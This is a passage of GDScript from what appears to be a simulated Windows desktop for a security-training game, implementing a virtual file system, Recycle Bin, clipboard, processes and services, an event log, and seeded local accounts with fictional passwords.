	_add_file(pictures, "deck_front.jpg", "Photo 2026-12-08 09:31 - visitor parking - building front desk, logged for the report")
	_add_file(pictures, "rack_view.jpg", "Photo 2026-12-08 13:04 - ACME server room - top-of-rack switch and patch panel")
	_add_file(pictures, "cert_expiry.png", "Capture 2026-12-09 15:22 - WKS-ANALYST-07 - certificate details for acme-cert-01")

func resolve(path: String) -> Dictionary:
	if path == "" or path == "/":
		return _root
	var node: Dictionary = _root
	for part in path.trim_prefix("/").split("/", false):
		if node["type"] != "folder":
			return {}
		var kids: Dictionary = node["children"]
		var key := part.to_lower()
		if not kids.has(key):
			return {}
		node = kids[key]
	return node

func children_of(path: String) -> Array:
	var node := resolve(path)
	if node.is_empty() or node["type"] != "folder":
		return []
	if not can("traverse", path):
		deny("traverse", path)
		return []
	var kids: Dictionary = node["children"]
	var out: Array = kids.values()
	out.sort_custom(_sort_items)
	return out

func _sort_items(a: Dictionary, b: Dictionary) -> bool:
	if a["type"] != b["type"]:
		return a["type"] == "folder"
	return String(a["name"]).to_lower() < String(b["name"]).to_lower()

func read_file(path: String) -> String:
	var node := resolve(path)
	if node.is_empty() or node["type"] != "file":
		return ""
	if not can("read", path):
		deny("read", path)
		return ""
	return node["content"]

func parent_path(path: String) -> String:
	var trimmed := path.trim_suffix("/")
	var idx := trimmed.rfind("/")
	if idx <= 0:
		return "/"
	return trimmed.substr(0, idx)

func make_folder(parent: String, name: String) -> bool:
	var node := resolve(parent)
	var clean := name.strip_edges()
	if node.is_empty() or node["type"] != "folder" or clean == "":
		return false
	if not can("write", parent):
		deny("write", parent)
		return false
	var kids: Dictionary = node["children"]
	if kids.has(clean.to_lower()):
		return false
	_add_folder(node, clean)
	files_changed.emit(parent)
	return true

func delete_item(path: String) -> bool:
	var parent := resolve(parent_path(path))
	var target := resolve(path)
	if parent.is_empty() or target.is_empty():
		return false
	if not can("delete", path):
		deny("delete", path)
		return false
	parent["children"].erase(String(target["name"]).to_lower())
	deleted_files.push_front({
		"path": path,
		"name": String(target.get("name", path.get_file())),
		"size": int(String(target.get("content", "")).length()),
		"by": session_user(),
		"when": sim_clock_text(),
	})
	while deleted_files.size() > 32:
		deleted_files.pop_back()
	files_changed.emit(parent_path(path))
	return true

# --- Recycle Bin ---------------------------------------------------------

const BIN_PATH := "/Recycle Bin"

func is_bin_path(path: String) -> bool:
	return path == BIN_PATH or path.begins_with(BIN_PATH + "/")

func _unique_child_path(parent: String, name: String) -> String:
	var base := (parent if parent == "/" else parent + "/")
	var ext := name.get_extension()
	var stem := name.get_basename() if ext != "" else name
	var suffix := "." + ext if ext != "" else ""
	var candidate := base + name
	var index := 1
	while not resolve(candidate).is_empty():
		index += 1
		candidate = base + stem + " (" + str(index) + ")" + suffix
	return candidate

# Deleting from the shell parks the item in the Recycle Bin with its original
# location recorded on the node, so it can be restored or thrown away on purpose.
func recycle_item(path: String) -> String:
	if is_bin_path(path):
		return ""
	var node := resolve(path)
	var bin := resolve(BIN_PATH)
	if node.is_empty() or bin.is_empty():
		return ""
	var target := _unique_child_path(BIN_PATH, String(node["name"]))
	if not move_item(path, target):
		return ""
	node["origin"] = path
	node["deleted"] = sim_long_stamp()
	files_changed.emit(BIN_PATH)
	log_event("System", 104, "Information", machine_name, String(node["name"]) + " was moved to the Recycle Bin from " + parent_path(path) + ".")
	return target

func bin_items() -> Array:
	var out: Array = []
	for node in children_of(BIN_PATH):
		if String(node.get("origin", "")) != "":
			out.append(node)
	return out

func bin_count() -> int:
	return bin_items().size()

func bin_origin(node: Dictionary) -> String:
	return String(node.get("origin", ""))

func bin_deleted(node: Dictionary) -> String:
	return String(node.get("deleted", ""))

# Restoring puts the item back where it came from, or into Documents when that
# folder no longer exists.
func restore_item(path: String) -> String:
	var node := resolve(path)
	if node.is_empty() or not is_bin_path(path):
		return ""
	var origin := String(node.get("origin", ""))
	var target := origin
	var parent := resolve(parent_path(origin))
	if origin == "" or parent.is_empty() or String(parent["type"]) != "folder":
		target = "/Documents/" + String(node["name"])
	if not resolve(target).is_empty() and resolve(target) != node:
		target = _unique_child_path(parent_path(target), String(node["name"]))
	if not move_item(path, target):
		return ""
	node.erase("origin")
	node.erase("deleted")
	files_changed.emit(BIN_PATH)
	files_changed.emit(parent_path(target))
	push_notification("Recycle Bin", String(node["name"]) + " restored to " + parent_path(target) + ".", "Storage")
	log_event("System", 104, "Information", machine_name, String(node["name"]) + " was restored to " + target + ".")
	return target

func empty_bin() -> int:
	var removed := 0
	for node in bin_items():
		if delete_item(String(node["path"])):
			removed += 1
	if removed > 0:
		files_changed.emit(BIN_PATH)
		push_notification("Recycle Bin", "%d item%s permanently deleted." % [removed, "" if removed == 1 else "s"], "Storage")
	return removed

func write_file(path: String, content: String) -> bool:
	var name := path.get_file()
	var parent := resolve(parent_path(path))
	if name == "" or parent.is_empty() or parent["type"] != "folder":
		return false
	if not can("write", parent_path(path)):
		deny("write", parent_path(path))
		return false
	var kids: Dictionary = parent["children"]
	var key := name.to_lower()
	if kids.has(key):
		var node: Dictionary = kids[key]
		if node["type"] != "file":
			return false
		node["content"] = content
	else:
		_add_file(parent, name, content)
	files_changed.emit(parent_path(path))
	return true

# --- Explorer clipboard --------------------------------------------------
# Copy and cut hold paths, not text: the paste has to preserve folders and
# permissions, so it goes through the same tree the rest of the shell reads.
var file_clipboard: Array = []
var file_clip_mode := "copy"

func clip_files(paths: Array, cut: bool) -> String:
	file_clipboard = []
	for raw in paths:
		var path := String(raw)
		if not resolve(path).is_empty() and path != "/" and path != BIN_PATH:
			file_clipboard.append(path)
	file_clip_mode = "cut" if cut else "copy"
	if file_clipboard.is_empty():
		return "Nothing can be copied from this selection."
	return str(file_clipboard.size()) + " item" + ("" if file_clipboard.size() == 1 else "s") + " ready to " + ("move" if cut else "copy") + "."

func duplicate_item(src_path: String, target_path: String) -> bool:
	var src := resolve(src_path)
	if src.is_empty():
		return false
	if String(src["type"]) == "file":
		return write_file(target_path, String(src["content"]))
	if not make_folder(parent_path(target_path), target_path.get_file()):
		return false
	for raw in (src["children"] as Dictionary).values():
		var child: Dictionary = raw
		if not duplicate_item(String(child["path"]), target_path + "/" + String(child["name"])):
			return false
	return true

func paste_files(folder: String) -> String:
	if file_clipboard.is_empty():
		return "The clipboard is empty."
	var parent := resolve(folder)
	if parent.is_empty() or String(parent["type"]) != "folder":
		return "Open a folder before you paste."
	var moving := file_clip_mode == "cut"
	var done := 0
	for raw in file_clipboard.duplicate():
		var path := String(raw)
		if resolve(path).is_empty():
			continue
		var name := path.get_file()
		var target := (folder if folder != "/" else "") + "/" + name
		if not resolve(target).is_empty():
			return name + " already exists in this folder. Rename it first."
		var ok := move_item(path, target) if moving else duplicate_item(path, target)
		if not ok:
			return "Could not " + ("move " if moving else "copy ") + name + " here."
		done += 1
	if moving:
		file_clipboard = []
	files_changed.emit(folder)
	return ("Moved " if moving else "Copied ") + str(done) + " item" + ("" if done == 1 else "s") + "."

# A new text file is an ordinary file from the moment it exists, so the
# editor, the terminal and the report all see the same content.
func create_text_file(folder: String, requested: String, content: String = "") -> String:
	var clean := requested.strip_edges()
	if clean == "":
		return "Give the file a name."
	if clean.get_extension() == "":
		clean += ".txt"
	var path := (folder if folder != "/" else "") + "/" + clean
	if not resolve(path).is_empty():
		return "That name is already used in this folder."
	if not write_file(path, content):
		return "Could not create the file here."
	files_changed.emit(folder)
	return path

func rename_item(path: String, new_name: String) -> bool:
	var clean := new_name.strip_edges()
	if clean == "" or clean.contains("/") or clean.contains("\\"):
		return false
	var parent := resolve(parent_path(path))
	var target := resolve(path)
	if parent.is_empty() or target.is_empty() or parent["type"] != "folder":
		return false
	if not can("write", parent_path(path)):
		deny("write", parent_path(path))
		return false
	var kids: Dictionary = parent["children"]
	var old_key := String(target["name"]).to_lower()
	var new_key := clean.to_lower()
	if new_key != old_key and kids.has(new_key):
		return false
	kids.erase(old_key)
	target["name"] = clean
	target["path"] = _join(String(parent["path"]), clean)
	_repath(target)
	kids[new_key] = target
	files_changed.emit(String(parent["path"]))
	return true

func move_item(path: String, target_path: String) -> bool:
	var src := resolve(path)
	var old_parent := resolve(parent_path(path))
	var new_parent := resolve(parent_path(target_path))
	var new_name := target_path.get_file()
	if src.is_empty() or old_parent.is_empty() or new_parent.is_empty() or new_name == "":
		return false
	if new_parent["type"] != "folder":
		return false
	if not can("delete", path):
		deny("delete", path)
		return false
	if not can("write", parent_path(target_path)):
		deny("write", parent_path(target_path))
		return false
	var kids: Dictionary = new_parent["children"]
	var key := new_name.to_lower()
	if kids.has(key):
		return false
	old_parent["children"].erase(String(src["name"]).to_lower())
	src["name"] = new_name
	src["path"] = target_path
	_repath(src)
	kids[key] = src
	files_changed.emit(parent_path(path))
	if parent_path(path) != parent_path(target_path):
		files_changed.emit(parent_path(target_path))
	return true

func copy_item(path: String, dest_folder: String) -> bool:
	var src := resolve(path)
	var dest := resolve(dest_folder)
	if src.is_empty() or dest.is_empty() or dest["type"] != "folder":
		return false
	if not can("read", path):
		deny("read", path)
		return false
	if not can("write", dest_folder):
		deny("write", dest_folder)
		return false
	var kids: Dictionary = dest["children"]
	var name := String(src["name"])
	var key := name.to_lower()
	if kids.has(key):
		name = name + " - Copy"
		key = name.to_lower()
		if kids.has(key):
			return false
	var clone: Dictionary = src.duplicate(true)
	clone["name"] = name
	clone["path"] = _join(String(dest["path"]), name)
	_repath(clone)
	kids[key] = clone
	files_changed.emit(dest_folder)
	return true

func _merge_fs(dst: Dictionary, src: Dictionary) -> void:
	if String(dst.get("type", "")) != "folder" or String(src.get("type", "")) != "folder":
		return
	var children: Dictionary = dst["children"]
	for name in src["children"].keys():
		var from: Dictionary = src["children"][name]
		if not children.has(name):
			children[name] = from.duplicate(true)
			continue
		var to: Dictionary = children[name]
		if String(to.get("type", "")) == "folder" and String(from.get("type", "")) == "folder":
			_merge_fs(to, from)

func _repath(node: Dictionary) -> void:
	var kids: Dictionary = node["children"]
	for key in kids.keys():
		var child: Dictionary = kids[key]
		child["path"] = _join(String(node["path"]), String(child["name"]))
		_repath(child)

func _join(base: String, name: String) -> String:
	return (base if base == "/" else base + "/") + name

func _add_folder(parent: Dictionary, name: String) -> Dictionary:
	var path := _child_path(parent, name)
	var node := {"name": name, "type": "folder", "path": path, "children": {}, "content": ""}
	parent["children"][name.to_lower()] = node
	return node

func _add_file(parent: Dictionary, name: String, content: String) -> Dictionary:
	var path := _child_path(parent, name)
	var node := {"name": name, "type": "file", "path": path, "children": {}, "content": content}
	parent["children"][name.to_lower()] = node
	return node

func _child_path(parent: Dictionary, name: String) -> String:
	var base: String = parent["path"]
	return (base if base == "/" else base + "/") + name

func child_by_name(parent: Dictionary, name: String) -> Dictionary:
	var kids: Dictionary = parent.get("children", {})
	return kids.get(name.to_lower(), {})

func _build_processes() -> void:
	# parent and service make the list a tree: a service owns its process, and
	# every app process descends from explorer.exe.
	system_processes = [
		{"pid": 4, "name": "System", "status": "Running", "cpu": 0.2, "ram": 24.0, "user": "SYSTEM", "kind": "system", "path": "C:\\Windows\\System32\\ntoskrnl.exe", "parent": 0, "priority": "Normal", "protected": true, "service": ""},
		{"pid": 108, "name": "Registry", "status": "Running", "cpu": 0.1, "ram": 12.0, "user": "SYSTEM", "kind": "system", "path": "C:\\Windows\\System32\\ntoskrnl.exe", "parent": 4, "priority": "Normal", "protected": true, "service": ""},
		{"pid": 412, "name": "smss.exe", "status": "Running", "cpu": 0.0, "ram": 2.0, "user": "SYSTEM", "kind": "system", "path": "C:\\Windows\\System32\\smss.exe", "parent": 4, "priority": "Normal", "protected": true, "service": ""},
		{"pid": 720, "name": "svchost.exe (NetworkService)", "status": "Running", "cpu": 0.4, "ram": 78.0, "user": "NETWORK SERVICE", "kind": "system", "path": "C:\\Windows\\System32\\svchost.exe", "parent": 412, "priority": "Normal", "protected": true, "service": ""},
		{"pid": 816, "name": "explorer.exe", "status": "Running", "cpu": 1.1, "ram": 182.0, "user": username, "kind": "shell", "path": "C:\\Windows\\explorer.exe", "parent": 412, "priority": "Normal", "protected": false, "service": ""},
		{"pid": 1120, "name": "dwm.exe", "status": "Running", "cpu": 0.7, "ram": 96.0, "user": username, "kind": "system", "path": "C:\\Windows\\System32\\dwm.exe", "parent": 412, "priority": "Normal", "protected": true, "service": ""},
		{"pid": 1440, "name": "MsMpEng.exe", "status": "Running", "cpu": 1.6, "ram": 240.0, "user": "SYSTEM", "kind": "service", "path": "C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe", "parent": 720, "priority": "Normal", "protected": false, "service": "WinDefend"},
		{"pid": 2088, "name": "VANTA-Agent.exe", "status": "Running", "cpu": 2.2, "ram": 214.0, "user": "SYSTEM", "kind": "service", "path": "C:\\Program Files\\VANTA\\Agent\\VANTA-Agent.exe", "parent": 720, "priority": "Above normal", "protected": false, "service": "VantaAgent"},
		{"pid": 2140, "name": "VantaEDR.exe", "status": "Running", "cpu": 1.8, "ram": 228.0, "user": "SYSTEM", "kind": "service", "path": "C:\\Program Files\\VANTA\\EDR\\VantaEDR.exe", "parent": 720, "priority": "High", "protected": false, "service": "VantaEDR"},
		{"pid": 3320, "name": "SearchIndexer.exe", "status": "Running", "cpu": 0.3, "ram": 68.0, "user": "SYSTEM", "kind": "service", "path": "C:\\Windows\\System32\\SearchIndexer.exe", "parent": 720, "priority": "Low", "protected": false, "service": "WSearch"},
		{"pid": 2964, "name": "VANTA-Sync.exe", "status": "Running", "cpu": 0.5, "ram": 96.0, "user": username, "kind": "background", "path": "C:\\Program Files\\VANTA\\Sync\\VANTA-Sync.exe", "parent": 720, "priority": "Low", "protected": false, "service": ""},
		{"pid": 3108, "name": "OneDrive.exe", "status": "Running", "cpu": 0.4, "ram": 132.0, "user": username, "kind": "background", "path": "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", "parent": 816, "priority": "Normal", "protected": false, "service": ""},
		{"pid": 3400, "name": "SecurityHealthService.exe", "status": "Running", "cpu": 0.2, "ram": 54.0, "user": "SYSTEM", "kind": "background", "path": "C:\\Windows\\System32\\SecurityHealthService.exe", "parent": 720, "priority": "Normal", "protected": false, "service": ""},
		{"pid": 4188, "name": "OUTLOOK.EXE", "status": "Running", "cpu": 0.9, "ram": 186.0, "user": username, "kind": "app", "path": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "parent": 816, "priority": "Normal", "protected": false, "service": ""},
		{"pid": 4420, "name": "ms-teams.exe", "status": "Running", "cpu": 1.4, "ram": 312.0, "user": username, "kind": "app", "path": "C:\\Program Files\\WindowsApps\\MSTeams\\ms-teams.exe", "parent": 816, "priority": "Normal", "protected": false, "service": ""},
		{"pid": 4652, "name": "vpncli.exe", "status": "Running", "cpu": 0.2, "ram": 48.0, "user": username, "kind": "app", "path": "C:\\Program Files\\VANTA\\VPN\\vpncli.exe", "parent": 816, "priority": "Normal", "protected": false, "service": "VantaVPN"},
	]
	services = [
		{"name": "Audiosrv", "description": "Windows Audio", "start": "Automatic", "status": "Running", "depends": [], "recovery": "Take no action"},
		{"name": "BFE", "description": "Base Filtering Engine", "start": "Automatic", "status": "Running", "depends": [], "recovery": "Restart the service"},
		{"name": "Dhcp", "description": "DHCP Client", "start": "Automatic", "status": "Running", "depends": ["BFE"], "recovery": "Take no action"},
		{"name": "Dnscache", "description": "DNS Client", "start": "Automatic", "status": "Running", "depends": ["Dhcp"], "recovery": "Restart the service"},
		{"name": "MpsSvc", "description": "Windows Defender Firewall", "start": "Automatic", "status": "Running", "depends": ["BFE"], "recovery": "Restart the service"},
		{"name": "VantaEDR", "description": "VANTA Endpoint Sensor", "start": "Automatic", "status": "Running", "depends": ["BFE"], "recovery": "Restart the service"},
		{"name": "VantaAgent", "description": "VANTA Agent", "start": "Automatic", "status": "Running", "depends": ["BFE"], "recovery": "Take no action"},
		{"name": "VantaVPN", "description": "VANTA VPN Client", "start": "Automatic", "status": "Running", "depends": ["Dhcp", "Dnscache"], "recovery": "Restart the service"},
		{"name": "WinDefend", "description": "Microsoft Defender Antivirus Service", "start": "Automatic", "status": "Running", "depends": ["BFE"], "recovery": "Take no action"},
		{"name": "WSearch", "description": "Windows Search", "start": "Automatic", "status": "Running", "depends": [], "recovery": "Take no action"},
		{"name": "SamSs", "description": "Security Accounts Manager", "start": "Automatic", "status": "Running", "depends": [], "recovery": "Take no action"},
		{"name": "Spooler", "description": "Print Spooler", "start": "Automatic", "status": "Stopped", "depends": [], "recovery": "Take no action"},
		{"name": "wuauserv", "description": "Windows Update", "start": "Manual", "status": "Stopped", "depends": ["BFE"], "recovery": "Take no action"},
		{"name": "TermService", "description": "Remote Desktop Services", "start": "Manual", "status": "Stopped", "depends": [], "recovery": "Take no action"},
	]

func sample_processes() -> Array:
	var out: Array = []
	for p in system_processes:
		var pid := int(p["pid"])
		if ended_processes.has(pid):
			continue
		var svc := String(p.get("service", ""))
		if svc != "" and not service_running(svc):
			continue
		var q: Dictionary = p.duplicate()
		# Workload moves the background rows too: a scan shows up in the
		# indexer and the sensor, not only in the tool that started it.
		var load := 0.0
		match String(q["kind"]):
			"service":
				load = activity_disk * 0.02 + activity_cpu * 0.06
			"background":
				load = activity_cpu * 0.04 + activity_net * 0.01
			_:
				load = randf_range(-0.05, 0.05)
		q["cpu"] = maxf(0.0, (float(q["cpu"]) + load) * priority_multiplier(pid))
		out.append(q)
	var layer = null
	if is_inside_tree():
		layer = get_tree().get_first_node_in_group("window_layer")
	if layer != null:
		for w in layer.get_windows():
			if not is_instance_valid(w):
				continue
			var app := _app_by_id(String(w.app_id))
			var tint := Color("#8b9dff")
			var icon := "monitor"
			if not app.is_empty():
				tint = app["tint"]
				icon = String(app["icon"])
			out.append({
				"pid": w.pid,
				"name": String(w.app_name) + ".exe",
				"status": "Running",
				"cpu": process_cpu_for(String(w.app_id)) * priority_multiplier(int(w.pid)),
				"ram": process_ram_for(String(w.app_id)),
				"user": username,
				"kind": "app",
				"path": "C:\\Program Files\\VANTA\\" + String(w.app_name) + ".exe",
				"icon": icon,
				"tint": tint,
				"parent": 816,
				"priority": priority_of(int(w.pid)),
				"protected": false,
				"service": "",
			})
	return out

# --- Process lifecycle ---------------------------------------------------
# Each process keeps the run it is on: when it started, whether it is running,
# stopped or crashed, and how many times it has been restarted.
var process_runtime: Dictionary = {}

func process_runtime_entry(pid: int) -> Dictionary:
	if not process_runtime.has(pid):
		process_runtime[pid] = {"status": "Running", "started": "", "restarts": 0}
	var entry: Dictionary = process_runtime[pid]
	return entry

func process_status(pid: int) -> String:
	if ended_processes.has(pid):
		return String(process_runtime_entry(pid).get("status", "Stopped"))
	return String(process_runtime_entry(pid).get("status", "Running"))

func process_by_pid(pid: int) -> Dictionary:
	for p in sample_processes():
		if int(p["pid"]) == pid:
			return p
	return {}

func priority_of(pid: int) -> String:
	return String(process_priorities.get(pid, "Normal"))

func priority_multiplier(pid: int) -> float:
	return float(PRIORITY_WEIGHT.get(priority_of(pid), 1.0))

func set_process_level(pid: int, level: String) -> bool:
	if not PRIORITY_WEIGHT.has(level):
		return false
	process_priorities[pid] = level
	return true

func service_by_name(service_name: String) -> Dictionary:
	for s in services:
		if String(s["name"]) == service_name:
			return s
	return {}

func service_running(service_name: String) -> bool:
	var s := service_by_name(service_name)
	return not s.is_empty() and String(s["status"]) == "Running"

func service_pid(service_name: String) -> int:
	for p in system_processes:
		if String(p.get("service", "")) == service_name and not ended_processes.has(int(p["pid"])):
			return int(p["pid"])
	return 0

func service_dependencies(service_name: String) -> Array:
	var s := service_by_name(service_name)
	return (s.get("depends", []) as Array).duplicate()

func service_dependents(service_name: String) -> Array:
	var out: Array = []
	var queue: Array = [service_name]
	while not queue.is_empty():
		var target := String(queue.pop_front())
		for raw in services:
			var service: Dictionary = raw
			var name := String(service["name"])
			if out.has(name) or name == service_name:
				continue
			if (service.get("depends", []) as Array).has(target) and service_running(name):
				out.append(name)
				queue.append(name)
	return out

# A start is refused while a dependency is down, exactly as the SCM refuses it.
func service_start_blockers(service_name: String) -> Array:
	var out: Array = []
	var s := service_by_name(service_name)
	for raw in s.get("depends", []):
		var dep := String(raw)
		var dependency := service_by_name(dep)
		if dependency.is_empty():
			continue
		if not service_running(dep):
			out.append(dep)
	return out

# Services own the tray: stopping the endpoint sensor is what changes the
# shield, exactly as it would on a real workstation.
func set_service(service_name: String, running: bool) -> bool:
	if not can("admin", "/"):
		deny("admin", "/")
		push_notification("Services", last_denial, "System")
		return false
	var s := service_by_name(service_name)
	if s.is_empty():
		return false
	if String(s.get("start", "")) == "Disabled" and running:
		log_event("System", 7000, "Error", machine_name, "The " + String(s["description"]) + " service failed to start: the service is disabled.", true)
		last_denial = "The " + String(s["description"]) + " service is disabled and cannot be started."
		return false
	if running:
		var blockers := service_start_blockers(service_name)
		if not blockers.is_empty():
			log_event("System", 7000, "Error", machine_name, "The " + String(s["description"]) + " service failed to start: it depends on " + String(blockers[0]) + ", which is not running.", true)
			last_denial = "The " + String(s["description"]) + " service depends on " + String(blockers[0]) + ", which is not running."
			return false
	var was := String(s["status"]) == "Running"
	if was == running:
		return true
	if not running:
		for dependent in service_dependents(service_name):
			set_service(String(dependent), false)
	s["status"] = "Running" if running else "Stopped"
	push_notification("Services", String(s["description"]) + (" started." if running else " stopped."), "System")
	log_event("System", 7036, "Information", machine_name, "The " + String(s["description"]) + " service entered the " + ("running" if running else "stopped") + " state.")
	match service_name:
		"VantaEDR":
			set_edr("Protected" if running else "Service Stopped")
		"VantaVPN":
			set_vpn(running)
	_check_incident_events("service_stopped", {"service": service_name, "running": running})
	return true

func set_service_start_type(service_name: String, kind: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	if kind not in ["Automatic", "Manual", "Disabled"]:
		return "That startup type is not valid."
	var s := service_by_name(service_name)
	if s.is_empty():
		return "That service does not exist."
	s["start"] = kind
	var code := "2"
	if kind == "Manual":
		code = "3"
	elif kind == "Disabled":
		code = "4"
	var values := registry_values(REG_SERVICES + "\\" + service_name).duplicate(true)
	values["Start"] = {"type": "DWORD", "data": code}
	registry[REG_SERVICES + "\\" + service_name] = values
	if kind == "Disabled" and service_running(service_name):
		set_service(service_name, false)
	log_event("System", 7040, "Information", machine_name, "The start type of the " + String(s["description"]) + " service was changed to " + kind.to_lower() + ".", true)
	return ""

func restart_service(service_name: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var s := service_by_name(service_name)
	if s.is_empty():
		return "That service does not exist."
	if not set_service(service_name, false):
		return last_denial
	if not set_service(service_name, true):
		return last_denial
	s["restarts"] = int(s.get("restarts", 0)) + 1
	log_event("System", 7036, "Information", machine_name, "The " + String(s["description"]) + " service was restarted from Computer Management.")
	return ""

# Task Manager's End task. Window processes are closed by the caller; services
# stop and background programs leave the list until the machine restarts them.
func end_process(pid: int) -> Dictionary:
	var p := process_by_pid(pid)
	if p.is_empty():
		return {"ok": false, "reason": "missing", "name": ""}
	if not can("admin", "/") and String(p.get("user", "")) != session_user():
		deny("admin", "/")
		return {"ok": false, "reason": "denied", "name": String(p["name"])}
	if bool(p.get("protected", false)):
		return {"ok": false, "reason": "protected", "name": String(p["name"])}
	var svc := String(p.get("service", ""))
	if svc != "":
		set_service(svc, false)
		return {"ok": true, "kind": "service", "service": svc, "name": String(p["name"])}
	ended_processes[pid] = true
	var runtime := process_runtime_entry(pid)
	runtime["status"] = "Stopped"
	log_event("System", 4689, "Information", machine_name, "A process has exited: " + String(p["name"]) + " (PID " + str(pid) + ").")
	return {"ok": true, "kind": String(p["kind"]), "name": String(p["name"])}

func start_process(pid: int) -> void:
	ended_processes.erase(pid)
	var runtime := process_runtime_entry(pid)
	runtime["status"] = "Running"
	runtime["started"] = sim_clock_text()

func restart_process(pid: int) -> Dictionary:
	var p := process_by_pid(pid)
	if p.is_empty():
		return {"ok": false, "reason": "missing"}
	if bool(p.get("protected", false)):
		return {"ok": false, "reason": "protected", "name": String(p["name"])}
	if not can("admin", "/") and String(p.get("user", "")) != session_user():
		deny("admin", "/")
		return {"ok": false, "reason": "denied", "name": String(p["name"])}
	var svc := String(p.get("service", ""))
	if svc != "":
		var error := restart_service(svc)
		return {"ok": error == "", "reason": error, "name": String(p["name"])}
	start_process(pid)
	var runtime := process_runtime_entry(pid)
	runtime["restarts"] = int(runtime.get("restarts", 0)) + 1
	log_event("System", 4688, "Information", machine_name, "A new process has been created: " + String(p["name"]) + " (PID " + str(pid) + ") after a restart.")
	return {"ok": true, "reason": "", "name": String(p["name"])}

# A simulated fault, so crash behaviour and service recovery can be observed.
func crash_process(pid: int) -> Dictionary:
	var p := process_by_pid(pid)
	if p.is_empty():
		return {"ok": false, "reason": "missing"}
	if bool(p.get("protected", false)):
		return {"ok": false, "reason": "protected", "name": String(p["name"])}
	if not can("admin", "/") and String(p.get("user", "")) != session_user():
		deny("admin", "/")
		return {"ok": false, "reason": "denied", "name": String(p["name"])}
	var name := String(p["name"])
	var runtime := process_runtime_entry(pid)
	runtime["status"] = "Crashed"
	runtime["restarts"] = int(runtime.get("restarts", 0))
	var svc := String(p.get("service", ""))
	log_event("Application", 1000, "Error", machine_name, "Faulting application name: " + name + ", version: 4.7.2.0, faulting module: ntdll.dll, exception code: 0xc0000005.", true)
	if svc == "":
		ended_processes[pid] = true
		return {"ok": true, "name": name, "recovery": "none", "crashed": true}
	set_service(svc, false)
	var service := service_by_name(svc)
	var recovery := String(service.get("recovery", "Take no action"))
	if recovery.begins_with("Restart"):
		log_event("System", 7031, "Error", machine_name, "The " + String(service["description"]) + " service terminated unexpectedly. It has done this 1 time(s). The following corrective action will be taken: Restart the service.", true)
		var error := restart_service(svc)
		if error != "":
			return {"ok": true, "name": name, "recovery": "failed", "crashed": true, "reason": error}
		return {"ok": true, "name": name, "recovery": "restarted", "crashed": true}
	return {"ok": true, "name": name, "recovery": "stopped", "crashed": true}

func _app_by_id(app_id: String) -> Dictionary:
	for a in apps:
		if String(a["id"]) == app_id:
			return a
	return {}

func startup_enabled(id: String) -> bool:
	return not startup_disabled.has(id)

func set_startup(id: String, enabled: bool) -> void:
	if enabled:
		startup_disabled.erase(id)
	else:
		startup_disabled[id] = true
	# A startup entry owns a real service or background program, so switching it
	# off stops that program the way a startup change would on a real machine.
	match id:
		"edr":
			set_service("VantaEDR", enabled)
		"vpn":
			set_service("VantaVPN", enabled)
		"agent":
			set_service("VantaAgent", enabled)
		"update":
			set_service("wuauserv", enabled)

func disk_usage_bytes(path: String = "/") -> int:
	var node := resolve(path)
	if node.is_empty():
		return 0
	if node["type"] == "file":
		return String(node["content"]).length()
	var total := 0
	for child in node["children"].values():
		total += disk_usage_bytes(String(child["path"]))
	return total

# --- Event log ----------------------------------------------------------
# Every subsystem writes here, so Event Viewer and Log Analyzer read one log
# instead of each inventing their own history.
const EVENT_MAX := 300
var event_seq := 0

func log_event(source: String, event_id: int, level: String, computer: String, message: String, notify: bool = false) -> Dictionary:
	event_seq += 1
	var entry := _event(sim_clock_text(), source, event_id, level, computer, message)
	entry["seq"] = event_seq
	event_log.push_front(entry)
	while event_log.size() > EVENT_MAX:
		event_log.pop_back()
	event_log_changed.emit()
	if notify:
		push_notification(source, message, computer)
	_check_correlations()
	# A detection rule sees every appended event, and a pack event may wait for
	# one specific line, so both read the same entry.
	_evaluate_detection(entry)
	_check_incident_events("event", {"entry": entry})
	return entry

func event_sources() -> Array:
	var seen: Dictionary = {}
	for raw in event_log:
		var source := String((raw as Dictionary).get("source", ""))
		if source != "":
			seen[source] = true
	var out: Array = seen.keys()
	out.sort()
	return out

func clear_event_log() -> void:
	if event_log.is_empty():
		return
	event_log = []
	correlation_seen = {}
	log_event("System", 104, "Information", machine_name, "The " + machine_name + " event log was cleared.")

# --- Local accounts, groups and privileges -------------------------------
const ACCOUNT_TYPES := ["Administrator", "Standard"]
const GROUP_NAMES := ["Administrators", "Users", "Remote Desktop Users", "Backup Operators", "Guests"]
const ADMIN_PRIVILEGES := ["SeDebugPrivilege", "SeBackupPrivilege", "SeRestorePrivilege", "SeTakeOwnershipPrivilege", "SeTcbPrivilege", "SeLoadDriverPrivilege"]
const USER_PRIVILEGES := ["SeChangeNotifyPrivilege", "SeIncreaseWorkingSetPrivilege", "SeShutdownPrivilege"]
var accounts: Array = []
var local_groups: Array = []
var session_account := ""

func _account_seed(account_name: String, full: String, kind: String, enabled: bool, description: String, last: String, age: int, password: String = DEFAULT_PASSWORD, expires: int = PASSWORD_EXPIRY_DAYS) -> Dictionary:
	return {
		"name": account_name, "full": full, "type": kind, "enabled": enabled,
		"description": description, "last": last, "password_age": age,
		"password": password, "expires_days": expires, "failed": 0,
		"locked_until": 0, "must_change": false,
	}

func _build_accounts() -> void:
	if not accounts.is_empty():
		return
	accounts = [
		_account_seed(username, user_name, "Administrator", true, "Security analyst · daily driver account", "Today 08:52", 41),
		_account_seed("Administrator", "Built-in administrator", "Administrator", true, "Built-in account for administering the computer", "Yesterday 17:40", 12, "Adm1n#Vanta"),
		_account_seed("svc_backup", "Backup service", "Standard", true, "Service account used by the backup agent", "Today 07:05", 186, "Svc!Backup2026", 365),
		_account_seed("helpdesk", "IT Helpdesk", "Standard", true, "Shared desk for tier 1 support", "Today 09:14", 96, "Helpdesk#1"),
		_account_seed("j.hale", "Jordan Hale", "Standard", false, "Former contractor · disabled at offboarding", "2026-09-30 16:12", 220, "Contractor#22"),
		_account_seed("Guest", "Guest", "Standard", false, "Built-in guest account", "Never", 0, "", 0),
	]
	# Remote Desktop Users and Backup Operators nest inside Users: a member
	# inherits everything Users may do, which is how local groups actually work.
	local_groups = [
		{"name": "Administrators", "description": "Full control of the computer", "members": ["Administrator", username], "parents": []},
		{"name": "Users", "description": "Standard day-to-day access", "members": [username, "svc_backup", "helpdesk", "j.hale", "Guest"], "parents": []},
